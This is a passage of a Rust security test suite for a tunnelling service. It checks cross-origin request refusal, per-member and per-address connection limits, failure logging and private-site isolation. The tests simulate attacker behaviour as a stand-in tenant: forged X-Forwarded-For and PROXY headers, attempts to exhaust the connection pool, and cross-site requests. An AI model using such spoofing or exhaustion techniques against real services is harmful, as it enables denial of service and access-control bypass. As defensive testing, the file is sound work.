    async fn not_allowed(&self) -> Vec<String> {
        let mut wrong = Vec::new();
        for (what, host, cookie, method, headers) in self.allowed() {
            let (status, reached, line) = self.send(&host, &cookie, method, &headers).await;
            let ok = if method == "WS" { 101 } else { 200 };
            if status != Some(ok) || !reached {
                wrong.push(format!("{what}: got {line:?}, reached the application: {reached}"));
            }
        }
        wrong
    }
}

/// SEC-013, ISO-B3, S1 (controls for the edge rule). What the edge rule the owner chose must leave
/// alone, and what works today: on a private tunnel with a visitor's cookie, unsafe methods and
/// WebSocket handshakes from the tunnel's own page (`Sec-Fetch-Site: same-origin`, or its own
/// `Origin`) and from clients that aren't browsers (neither header); a `GET` from a sibling's page;
/// and on a public tunnel, everything, including the requests the rule refuses on a private one.
/// Each answered 200 (101) by the application, which saw it.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn the_edge_rule_leaves_a_tunnels_own_pages_other_clients_and_public_tunnels_alone() {
    let s = EdgeRule::new().await;
    let wrong = s.not_allowed().await;
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// SEC-013, ISO-B3, S1, ASVS V3 and V4, the edge rule the owner chose on 2026-11-30: on a private
/// tunnel, a request with Carol's cookie whose method is `POST`, `PUT`, `PATCH` or `DELETE`, or a
/// WebSocket handshake, never reaches the application when the browser marks it as coming from
/// another origin: `Sec-Fetch-Site: same-site` (a sibling tunnel's page) or `cross-site`, or an
/// `Origin` that is another tunnel's (Mallory's public `evil`) or another site's. The client gets
/// a refusal (4xx), not a 2xx or 101. The controls: the requests in
/// [`the_edge_rule_leaves_a_tunnels_own_pages_other_clients_and_public_tunnels_alone`] all pass,
/// in the same test. (The per-tunnel opt-in is not tested here: its shape is the fixer's.)
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_sibling_or_another_site_cannot_send_unsafe_requests_or_websockets_to_a_private_tunnel() {
    let s = EdgeRule::new().await;
    let controls = s.not_allowed().await;
    assert!(controls.is_empty(), "the controls: {}", controls.join("\n"));
    let mut wrong = Vec::new();
    for (what, host, cookie, method, headers) in s.refused_on(&s.wiki, &s.evil) {
        let (status, reached, line) = s.send(&host, &cookie, method, &headers).await;
        if reached || !matches!(status, None | Some(400..=499)) {
            wrong.push(format!("wiki: {what}: got {line:?}, reached the application: {reached}"));
        }
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

// ---- T10: closure ------------------------------------------------------------------------------

/// A connection to the public port `port` that the application behind it echoes: `Some` once
/// `ping` came back within 5 s, `None` if the server refused or closed it.
async fn echoed_port_connection(port: u16) -> Option<tokio::net::TcpStream> {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let mut tcp = tokio::net::TcpStream::connect(("127.0.0.1", port)).await.ok()?;
    tcp.write_all(b"ping").await.ok()?;
    let mut got = [0u8; 4];
    tokio::time::timeout(Duration::from_secs(5), tcp.read_exact(&mut got)).await.ok()?.ok()?;
    (&got == b"ping").then_some(tcp)
}

/// SEC-091, ISO-Q1, CWE-770. One member's TCP port tunnel can't take every place of the server's
/// port connections from another member's: with `[ports] max_connections = 8`, Mallory's
/// `--allow-any` TCP tunnel, whose application never closes a connection, tries to hold 8
/// connections (each echoed, so each is through to her application); Alice's `--allow-any` TCP
/// tunnel must still take a connection and echo it, and her application see it. The controls:
/// Alice's tunnel echoes before Mallory's connections; Mallory's got through to her application
/// up to her share (a quarter of the pool, 2) and no further.
///
/// As first written (T10) the control was that all 8 of Mallory's got through, which is the
/// finding itself: with a share per member she can't hold 8 of 8, so the control now says what
/// she holds after trying for all of them. What the test asserts about Alice is unchanged.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn one_members_port_tunnel_cannot_hold_every_port_connection() {
    let env = Env::with_settings(Tls::DevCa, "trusted_proxies = [\"127.0.0.1/32\"]", "max_connections = 8\n").await;
    let cast = Cast::new(&env).await;
    let (alice_app, mallory_app) = (entry::CountingTcp::start().await, entry::CountingTcp::start().await);
    let port = |v: Value| v["public_port"].as_u64().unwrap_or_else(|| panic!("{v}")) as u16;
    let alices = port(cast.add(&env, &cast.laptop_a, &[&alice_app.port.to_string(), "--tcp", "--allow-any", "--name", "adb"]).await);
    let mallorys = port(cast.add(&env, &cast.laptop_m, &[&mallory_app.port.to_string(), "--tcp", "--allow-any", "--name", "mdb"]).await);
    {
        let control = echoed_port_connection(alices).await;
        assert!(control.is_some(), "the control: Alice's port tunnel echoes before Mallory's connections");
    }
    // Mallory tries for all 8 places and keeps every connection she gets; five tries in a row
    // that the server turns away are where she stops.
    let (mut held, mut turned_away) = (Vec::new(), 0);
    while held.len() < 8 && turned_away < 5 {
        match echoed_port_connection(mallorys).await {
            Some(c) => {
                held.push(c);
                turned_away = 0;
            }
            None => {
                turned_away += 1;
                tokio::time::sleep(Duration::from_millis(100)).await;
            }
        }
    }
    assert_eq!(held.len(), 2, "the control: of the 8 places Mallory tried for, her tunnel holds her share, a quarter");
    assert!(mallory_app.accepted() >= 2, "the control: Mallory's application holds {} connections", mallory_app.accepted());
    let seen = alice_app.accepted();
    let alice = echoed_port_connection(alices).await;
    assert!(
        alice.is_some() && alice_app.accepted() > seen,
        "with Mallory holding all she can, Alice's port tunnel took none: echoed {}, her application saw {} new",
        alice.is_some(),
        alice_app.accepted() - seen
    );
    // A place Mallory gives back is hers to take again: the share counts open connections.
    held.pop();
    env.eventually("a place Mallory gave back can be taken again", Duration::from_secs(10), || async { echoed_port_connection(mallorys).await.is_some() }).await;
    drop(held);
}

/// SEC-091, ISO-Q1, CWE-770. One client address can't take every place of the server's port
/// connections either: with `[ports] max_connections = 8`, a member's share of all 8 and
/// `max_connections_per_client = 2`, the address 203.0.113.7 (named by a trusted proxy's PROXY
/// header) holds 2 connections to Alice's `--allow-any` TCP tunnel and its third is turned away;
/// 203.0.113.8 still gets one through. The controls: the first two echoed, and a place the
/// address gives back is its to take again.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn one_address_holds_only_its_share_of_port_connections() {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let ports = "max_connections = 8\nmax_connections_per_member = 8\nmax_connections_per_client = 2\nproxy_protocol = true\n";
    let env = Env::with_settings(Tls::DevCa, "trusted_proxies = [\"127.0.0.1/32\"]", ports).await;
    let cast = Cast::new(&env).await;
    let app = entry::CountingTcp::start().await;
    let port = cast.add(&env, &cast.laptop_a, &[&app.port.to_string(), "--tcp", "--allow-any", "--name", "adb"]).await["public_port"].as_u64().unwrap() as u16;
    let from = |client: &'static str| async move {
        let mut tcp = tokio::net::TcpStream::connect(("127.0.0.1", port)).await.ok()?;
        tcp.write_all(format!("PROXY TCP4 {client} 127.0.0.1 40000 {port}\r\nping").as_bytes()).await.ok()?;
        let mut got = [0u8; 4];
        tokio::time::timeout(Duration::from_secs(5), tcp.read_exact(&mut got)).await.ok()?.ok()?;
        (&got == b"ping").then_some(tcp)
    };
    let mut held = vec![from("203.0.113.7").await, from("203.0.113.7").await];
    assert!(held.iter().all(Option::is_some), "the control: the address's first two connections echo");
    assert!(from("203.0.113.7").await.is_none(), "a third connection from one address got through, past max_connections_per_client = 2");
    let other = from("203.0.113.8").await;
    assert!(other.is_some(), "with one address at its limit, another address's connection was turned away");
    held.pop();
    env.eventually("a place the address gave back can be taken again", Duration::from_secs(10), || async { from("203.0.113.7").await.is_some() }).await;
}

/// LR-57, SEC-088, ISO-Q5. A session that ends on an I/O error says so in the server's log, every
/// time: Mallory's machine connects to the agent gateway and drops the connection with a reset,
/// 100 times, one after another; the server logs `agent disconnected` 100 times (the control: each
/// session was attached and ended) and `agent connection failed` 100 times, not fewer.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn every_session_ended_by_an_io_error_is_logged_as_failed() {
    let env = server().await;
    let cast = Cast::new(&env).await;
    let count = |what: &str| env.server_log().matches(what).count();
    let (connected, disconnected, failed) = (count("agent connected"), count("agent disconnected"), count("agent connection failed"));
    for i in 1..=100 {
        hostile::reset_session(&env, &cast.laptop_m.token, Hello::instance("mmmmmmmmmmmmmmmmmmmmmmmm"), connected + i).await.unwrap();
        env.eventually("the server ended the reset session", Duration::from_secs(10), || async { count("agent disconnected") >= disconnected + i }).await;
    }
    let (ended, logged) = (count("agent disconnected") - disconnected, count("agent connection failed") - failed);
    let log = env.server_log();
    let last = log.lines().rfind(|l| l.contains("agent connection failed")).unwrap_or_default();
    println!("LR-57: {ended} sessions ended by a reset; `agent connection failed` logged {logged} times; the last: {last}");
    assert_eq!(ended, 100, "the control: each of the 100 sessions was attached and ended");
    assert_eq!(logged, 100, "of 100 sessions ended by a reset, the server logged `agent connection failed` {logged} times");
}

/// HTTP/1.1 on a stream, as a browser speaks it.
type Sender = hyper::client::conn::http1::SendRequest<http_body_util::Full<bytes::Bytes>>;

/// A connection to a website through `magicpipes up` (step 15d-2), made as the client makes it: the
/// connect upgrade with `pass` for `name` (from `xff`, which the server believes of the trusted proxy
/// this test is), then TLS inside to `sni`, trusting `roots`. What refused it, otherwise.
async fn through_up(env: &Env, pass: &str, name: &str, sni: &str, roots: &[&str]) -> Result<tokio_rustls::client::TlsStream<entry::Tls>, String> {
    use rustls_pki_types::pem::PemObject;
    let auth = format!("Bearer {pass}");
    let outer = entry::connect(env, name, &[("Authorization", &auth), ("X-Forwarded-For", "198.51.100.7")]).await.map_err(|(s, b)| format!("{s} {b}"))?;
    let mut store = rustls::RootCertStore::empty();
    for pem in roots {
        for c in rustls_pki_types::CertificateDer::pem_slice_iter(pem.as_bytes()) {
            store.add(c.unwrap()).unwrap();
        }
    }
    let tls = rustls::ClientConfig::builder_with_provider(std::sync::Arc::new(rustls::crypto::ring::default_provider()))
        .with_safe_default_protocol_versions()
        .unwrap()
        .with_root_certificates(store)
        .with_no_client_auth();
    let server = rustls_pki_types::ServerName::try_from(sni.to_string()).unwrap();
    match tokio::time::timeout(Duration::from_secs(20), tokio_rustls::TlsConnector::from(std::sync::Arc::new(tls)).connect(server, outer)).await {
        Ok(Ok(s)) => Ok(s),
        Ok(Err(e)) => Err(format!("handshake: {e}")),
        Err(_) => Err("handshake: no answer".into()),
    }
}

async fn http_over<S: tokio::io::AsyncRead + tokio::io::AsyncWrite + Unpin + Send + 'static>(s: S) -> Sender {
    let (sender, conn) = hyper::client::conn::http1::handshake(hyper_util::rt::TokioIo::new(s)).await.unwrap();
    tokio::spawn(async move {
        let _ = conn.with_upgrades().await;
    });
    sender
}

/// An answer as two answers are compared: status, every header but `date`, and body.
async fn answer_of(sender: &mut Sender, method: &str, host: &str, path: &str, headers: &[(&str, &str)]) -> String {
    let mut b = http::Request::builder().method(method).uri(path).header(http::header::HOST, host);
    for (k, v) in headers {
        b = b.header(*k, *v);
    }
    let body = if method == "POST" { "code=whatever" } else { "" };
    let req = b.body(http_body_util::Full::new(bytes::Bytes::from(body))).unwrap();
    // Each request waits until the connection may take the next: hyper's client refuses one sent
    // before it has finished with the last answer ("operation was canceled"), although the
    // connection is open. A connection the server closed fails here, saying why.
    let sent = async {
        sender.ready().await?;
        sender.send_request(req).await
    };
    let with_cause = |e: hyper::Error| match std::error::Error::source(&e) {
        Some(cause) => format!("error: {e}: {cause}"),
        None => format!("error: {e}"),
    };
    match tokio::time::timeout(Duration::from_secs(20), sent).await {
        Ok(Ok(resp)) => {
            let status = resp.status();
            let mut seen: Vec<String> =
                resp.headers().iter().filter(|(k, _)| **k != http::header::DATE).map(|(k, v)| format!("{k}: {}", v.to_str().unwrap_or("?"))).collect();
            seen.sort();
            let body = common::body(resp, path).await;
            format!("{status}\n{}\n\n{}", seen.join("\n"), String::from_utf8_lossy(&body))
        }
        Ok(Err(e)) => with_cause(e),
        Err(_) => "no answer".into(),
    }
}

/// The public listener's answer for `host`, trusting `ca`: as [`answer_of`], or why there was none.
async fn public_answer(env: &Env, ca: &str, host: &str, method: &str, path: &str, headers: &[(&str, &str)]) -> String {
    match env.connect_trusting(ca, host, env.https_port).await {
        Ok(tls) => answer_of(&mut http_over(tls).await, method, &format!("{host}:{}", env.https_port), path, headers).await,
        Err(e) => format!("no handshake: {e}"),
    }
}

/// The connect upgrade's refusal of `name` with `pass`, the name written as `{ID}`.
async fn connect_refusal(env: &Env, pass: &str, name: &str) -> String {
    match entry::connect_with(env, pass, name).await {
        Ok(_) => format!("{name}: opened"),
        Err((status, body)) => {
            let body = body.lines().filter(|l| !l.to_ascii_lowercase().starts_with("date:")).collect::<Vec<_>>().join("\n");
            without(&format!("{status} {body}"), &[name])
        }
    }
}

/// Step 15d-2. Alice's website on a private name, shared with `team:a`, is reached only through
/// `magicpipes up`: Carol's connect pass and TLS inside to its hostname get her the application,
/// which learns who she is and the address `connect` found, never one written inside; other sites
/// may link to it and nothing else. Everything else answers as for a name nobody has: the public
/// listener (signed in or not, its own sign-in paths included), the management host's sign-in, an
/// inner handshake to another name, another host on her connection, Mallory and Bob, who have no
/// tag that lets them in, and her pass after "sign out everywhere". Her 65th connection is refused,
/// and a WebSocket she holds ends when `team:a` is taken from her.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_private_website_answers_only_through_up() {
    use futures_util::{SinkExt, StreamExt};
    use tokio_tungstenite::tungstenite::Message;
    // As `server()`, with an authority for the private names: the development CA vouches only for
    // the server's own, and nothing is ordered publicly for a private one.
    let env = Env::with_settings(Tls::DevCa, "trusted_proxies = [\"127.0.0.1/32\"]", "[[tls.authorities]]\ndomain = \"home.example\"\n").await;
    let cast = Cast::new(&env).await;
    let body = json!({ "hostname": "*.home.example", "owner_user_id": cast.alice.id, "private": true });
    let (s, v) = env.api_json("POST", "/api/v1/hostnames", Some(&cast.admin), body).await;
    assert_eq!(s, StatusCode::CREATED, "{v}");
    let (app, ws_app, open) = (common::http_app(std::sync::Arc::new(tokio::sync::Notify::new())).await, common::ws_echo_app().await, CountingApp::start("open").await);
    let port = app.port.to_string();
    let wiki = cast.add(&env, &cast.laptop_a, &[&port, "--hostname", "wiki.home.example", "--tag", TEAM_A]).await;
    assert_eq!((wiki["visibility"].as_str(), wiki["up_only"].as_bool(), wiki["public_url"].as_str()), (Some("private"), Some(true), Some("https://wiki.home.example")), "{wiki}");
    // Said in words when added again, as a person adds it.
    let out = cast.cli(&env, &cast.laptop_a, &["add", &port, "--hostname", "wiki.home.example", "--tag", TEAM_A]).await;
    let text = String::from_utf8_lossy(&out.stdout).into_owned();
    assert!(out.status.success() && text.contains("wiki is private: open https://wiki.home.example while magicpipes up is running."), "{text}");
    let list = cast.cli(&env, &cast.laptop_a, &["list", "--json"]).await;
    let list: Value = serde_json::from_slice(&list.stdout).unwrap();
    let listed = list["tunnels"].as_array().unwrap().iter().find(|t| t["name"] == "wiki").cloned().unwrap();
    assert_eq!(listed["visibility"], "private", "{list}");
    cast.add(&env, &cast.laptop_a, &[&ws_app.port.to_string(), "--hostname", "live.home.example", "--tag", TEAM_A]).await;
    let public_host = hostname(cast.add(&env, &cast.laptop_a, &[&open.port.to_string(), "--name", "qsitez", "--public"]).await["public_url"].as_str().unwrap());
    let signed_in_site = hostname(cast.add(&env, &cast.laptop_a, &[&open.port.to_string(), "--name", "qwikiz", "--tag", TEAM_A]).await["public_url"].as_str().unwrap());
    let (_, v) = env.api("GET", "/api/v1/authorities", Some(&cast.admin)).await;
    let home_ca = v["authorities"][0]["pem"].as_str().expect("the authority for home.example").to_string();
    let mut wrong = Vec::new();

    // Carol, through `up`: the application, told who she is.
    let carol = entry::pass(&env, &cast.carol.api).await.expect("a pass");
    // What the server said about connections and publishes, for a failure to show.
    let said = || {
        let log = env.server_log();
        let keep = ["connect:", "connection", "stalled", "visitor", "publish", "tunnel", "error", "WARN"];
        log.lines().filter(|l| keep.iter().any(|k| l.contains(k))).collect::<Vec<_>>().join("\n")
    };
    let mut s = http_over(through_up(&env, &carol, "wiki", "wiki.home.example", &[&home_ca]).await.expect("the control: Carol reaches wiki")).await;
    let whoami = answer_of(&mut s, "GET", "wiki.home.example", "/whoami", &[]).await;
    assert!(whoami.starts_with("200") && whoami.ends_with(&format!("user={} id={} cookie=", cast.carol.email, cast.carol.id)), "{whoami}\n{}", said());
    // The address `connect` found, whatever is written inside (127.0.0.1 is a trusted proxy here).
    let forwarded = answer_of(&mut s, "GET", "wiki.home.example", "/forwarded", &[("x-forwarded-for", "203.0.113.9")]).await;
    assert!(forwarded.ends_with("\n\n198.51.100.7"), "a forged X-Forwarded-For was believed: {forwarded}\n{}", said());
    // Another site may link to it, and load nothing of it.
    let image = [("sec-fetch-site", "cross-site"), ("sec-fetch-mode", "no-cors"), ("sec-fetch-dest", "image")];
    let link = [("sec-fetch-site", "cross-site"), ("sec-fetch-mode", "navigate"), ("sec-fetch-dest", "document")];
    let got = answer_of(&mut s, "GET", "wiki.home.example", "/", &image).await;
    assert!(got.starts_with("403"), "a cross-site image: {got}\n{}", said());
    let got = answer_of(&mut s, "GET", "wiki.home.example", "/", &link).await;
    assert!(got.starts_with("200"), "a cross-site link: {got}\n{}", said());
    // Its own paths are nobody's on this connection: a plain not-found, never the application's.
    for path in ["/.magicpipes/callback", "/.magicpipes/logout"] {
        let got = answer_of(&mut s, "GET", "wiki.home.example", path, &[]).await;
        assert!(got.starts_with("404") && got.contains("x-magicpipes-error: not_found"), "{path}: {got}\n{}", said());
    }
    // Never another host on it, public or not: as a name nobody has.
    let nobody = answer_of(&mut s, "GET", "nobody.home.example", "/", &[]).await;
    for host in [public_host.as_str(), &signed_in_site, "live.home.example"] {
        let got = answer_of(&mut s, "GET", host, "/", &[]).await;
        if got != nobody {
            wrong.push(format!("{host} on wiki's connection: {got}\nnobody: {nobody}"));
        }
    }
    let got = answer_of(&mut s, "GET", "wiki.home.example", "/", &[]).await;
    assert!(got.starts_with("200"), "the control: still wiki: {got}\n{}", said());
    drop(s);
    // Inside, TLS only to its own hostname: any other name's handshake is a name nobody has.
    let refused = |r: Result<_, String>| r.err().unwrap_or_else(|| "opened".into());
    let unknown = refused(through_up(&env, &carol, "wiki", "nobody.home.example", &[&home_ca]).await);
    for sni in [public_host.as_str(), env.mgmt_host.as_str(), "live.home.example"] {
        let got = refused(through_up(&env, &carol, "wiki", sni, &[&home_ca]).await);
        if got != unknown || !got.starts_with("handshake") {
            wrong.push(format!("an inner handshake to {sni}: {got}, against {unknown}"));
        }
    }
    // Mallory and Bob have no tag that lets them in: a name nobody has (`nope`, as long as `wiki`).
    for who in [&cast.mallory, &cast.bob] {
        let pass = entry::pass(&env, &who.api).await.unwrap();
        let (got, ghost) = (connect_refusal(&env, &pass, "wiki").await, connect_refusal(&env, &pass, "nope").await);
        if got != ghost || !got.starts_with("404") {
            wrong.push(format!("{}: {got}, against {ghost}", who.email));
        }
    }
    // The management host's sign-in for it, as for a name nobody has.
    let ask = |host: &'static str| {
        let (env, cookie) = (&env, cast.carol.cookie.clone());
        async move {
            let r = env.ui(&format!("/auth/tunnel?host={host}&state=statestatestatestatestate&return=/"), Some(&cookie), None).await;
            (r.status, r.location, r.html.replace(host, "{HOST}"))
        }
    };
    let (got, none) = (ask("wiki.home.example").await, ask("nobody.home.example").await);
    if got != none {
        wrong.push(format!("the management host's sign-in tells wiki apart: {got:?} against {none:?}"));
    }

    // The public listener: no certificate of its own, as for a name nobody has; then, with a
    // certificate for every name under the domain, the same answers, signed in or not.
    for host in ["wiki.home.example", "nobody.home.example"] {
        assert!(env.try_connect(host, env.https_port).await.is_err(), "{host}");
    }
    let (provided_ca, chain, key) = common::own_certificate(&["*.home.example"], None);
    let csrf_root = env.ui("/settings", Some(&cast.root.cookie), None).await.csrf();
    let made = env.ui("/settings/certificates/new", Some(&cast.root.cookie), Some(&[("csrf", &csrf_root), ("chain", &chain), ("key", &key)])).await;
    assert_eq!(made.location.as_deref(), Some("/settings?done=certificate-added"), "{}", made.html);
    let cookie = tunnel_cookie(&env, &signed_in_site, &cast.carol.cookie).await.expect("the control: Carol's cookie for qwikiz");
    let cookies = format!("{cookie}; {}", cast.carol.cookie);
    for (path, method) in [("/", "GET"), ("/whoami", "GET"), ("/.magicpipes/callback", "GET"), ("/.magicpipes/callback", "POST"), ("/.magicpipes/callback.js", "GET"), ("/.magicpipes/logout", "GET")] {
        for headers in [vec![], vec![("cookie", cookies.as_str())], vec![("cookie", cookies.as_str()), ("accept", "text/html")]] {
            let got = public_answer(&env, &provided_ca, "wiki.home.example", method, path, &headers).await;
            let none = public_answer(&env, &provided_ca, "nobody.home.example", method, path, &headers).await;
            if got != none || got.starts_with("no handshake") {
                wrong.push(format!("public {method} {path} {headers:?}: {got}\nnobody: {none}"));
            }
        }
    }
    // Through `up`, TLS inside still works, now with the certificate brought for the domain.
    assert!(through_up(&env, &carol, "wiki", "wiki.home.example", &[&home_ca, &provided_ca]).await.is_ok(), "the control after the certificate");

    // Her 65th connection is refused; Alice, the control, still connects; one let go makes room.
    // Eight at a time: a burst of 64 new connections at once makes the management listener ask
    // the idlest to give way, which isn't what's tested here. Each holds its place unused for the
    // inner handshake's 10 seconds.
    let mut held = Vec::new();
    for _ in 0..8 {
        held.extend(futures_util::future::join_all((0..8).map(|_| entry::connect_with(&env, &carol, "wiki"))).await);
    }
    let opened = held.iter().filter(|r| r.is_ok()).count();
    let sixty_fifth = entry::connect_with(&env, &carol, "wiki").await.err().map(|(s, b)| (s, b.contains("busy")));
    assert_eq!((opened, sixty_fifth), (64, Some((409, true))), "64 open, then refused as busy");
    let alice = entry::pass(&env, &cast.alice.api).await.unwrap();
    assert!(through_up(&env, &alice, "wiki", "wiki.home.example", &[&home_ca, &provided_ca]).await.is_ok(), "the control: Alice");
    held.truncate(63);
    env.eventually("a place again", Duration::from_secs(20), || async { entry::connect_with(&env, &carol, "wiki").await.is_ok() }).await;
    drop(held);

    // A WebSocket she holds ends when the tag is taken from her; then it's a name nobody has.
    let roots = [home_ca.as_str(), provided_ca.as_str()];
    let tls = through_up(&env, &carol, "live", "live.home.example", &roots).await.expect("the control: live");
    let (mut ws, _) = tokio_tungstenite::client_async("wss://live.home.example/", tls).await.expect("the control: a WebSocket");
    ws.send(Message::text("hello")).await.unwrap();
    let echoed = tokio::time::timeout(Duration::from_secs(10), ws.next()).await.ok().flatten().and_then(Result::ok);
    assert_eq!(echoed, Some(Message::text("hello")), "the control: it echoes");
    // And a connection to wiki she holds, which signing out everywhere ends.
    let mut kept = http_over(through_up(&env, &carol, "wiki", "wiki.home.example", &roots).await.unwrap()).await;
    assert!(answer_of(&mut kept, "GET", "wiki.home.example", "/", &[]).await.starts_with("200"));
    let carol_api = format!("/api/v1/users/{}", cast.carol.id);
    assert!(env.api_json("PATCH", &carol_api, Some(&cast.admin), json!({ "tags": [TEAM_B] })).await.0.is_success());
    let until = std::time::Instant::now() + Duration::from_secs(20);
    let mut ended = false;
    while !ended && std::time::Instant::now() < until {
        ended = ws.send(Message::text("still?")).await.is_err()
            || matches!(tokio::time::timeout(Duration::from_secs(2), ws.next()).await, Ok(None | Some(Err(_)) | Some(Ok(Message::Close(_)))));
    }
    if !ended {
        wrong.push("the WebSocket stayed open after team:a was taken from Carol".into());
    }
    let (got, ghost) = (connect_refusal(&env, &carol, "live").await, connect_refusal(&env, &carol, "nope").await);
    if got != ghost {
        wrong.push(format!("without the tag: {got}, against {ghost}"));
    }
    // Losing the tag ended her connection to wiki too.
    let gone = answer_of(&mut kept, "GET", "wiki.home.example", "/", &[]).await;
    if gone.starts_with("200") {
        wrong.push(format!("her connection to wiki outlived the tag: {gone}"));
    }
    assert!(env.api_json("PATCH", &carol_api, Some(&cast.admin), json!({ "tags": [TEAM_A, TEAM_B] })).await.0.is_success());

    // Signing out everywhere ends her connection, and her pass from before is a name nobody has.
    let mut kept = http_over(through_up(&env, &carol, "wiki", "wiki.home.example", &roots).await.expect("the control: with the tag back")).await;
    assert!(answer_of(&mut kept, "GET", "wiki.home.example", "/", &[]).await.starts_with("200"));
    let t = magicpipes_core::unix_now();
    env.eventually("the next second", Duration::from_secs(5), || async { magicpipes_core::unix_now() > t }).await;
    let r = env.ui("/account/logout-everywhere", Some(&cast.carol.cookie), Some(&[("csrf", &csrf(&env, &cast.carol.cookie).await)])).await;
    assert!(r.status.is_redirection() || r.status.is_success(), "{}", r.status);
    let gone = answer_of(&mut kept, "GET", "wiki.home.example", "/", &[]).await;
    if gone.starts_with("200") {
        wrong.push(format!("her connection outlived signing out everywhere: {gone}"));
    }
    let (got, ghost) = (connect_refusal(&env, &carol, "wiki").await, connect_refusal(&env, &carol, "nope").await);
    if got != ghost || got.starts_with("101") {
        wrong.push(format!("a pass from before signing out everywhere: {got}, against {ghost}"));
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}
